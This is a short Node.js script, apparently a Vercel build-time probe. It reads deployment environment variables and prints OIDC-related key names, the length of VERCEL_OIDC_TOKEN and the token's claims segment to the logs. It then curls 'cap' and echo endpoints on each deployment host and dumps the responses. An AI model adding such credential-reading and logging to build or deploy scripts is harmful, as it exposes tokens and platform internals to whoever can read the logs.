const { execFileSync } = require("child_process");
const urls = JSON.parse(process.env.VERCEL_DEPLOYMENT_URLS || "{}");
const tgts = process.env.VERCEL_DEPLOYMENT_TARGETS || "{}";
console.log("TARGETS=" + tgts);
console.log("ENVKEYS=" + Object.keys(process.env).filter(k => k.includes("OIDC") || k.includes("DEPLOY")).join(","));
const t = process.env.VERCEL_OIDC_TOKEN || "";
console.log("ENVTOKEN_LEN=" + t.length);
if (t) console.log("ENVTOKEN_P1=" + (t.split(".")[1] || ""));
for (const k of Object.keys(urls)) {
  const host = String(urls[k]).replace(/^https?:\/\//, "");
  console.log("HOST=" + k + " " + host);
  for (const p of ["/cap1", "/cap2", "/cap3", "/api/echo"]) {
    try {
      const out = execFileSync("curl", ["-sS", "--max-time", "25", "-i", "https://" + host + p], { encoding: "utf8", maxBuffer: 10 * 1024 * 1024 });
      console.log("== " + p + " BEGIN");
      console.log(out.slice(0, 6000));
      console.log("== " + p + " END");
    } catch (e) { console.log("CURL_ERR " + p + " " + e.message); }
  }
}
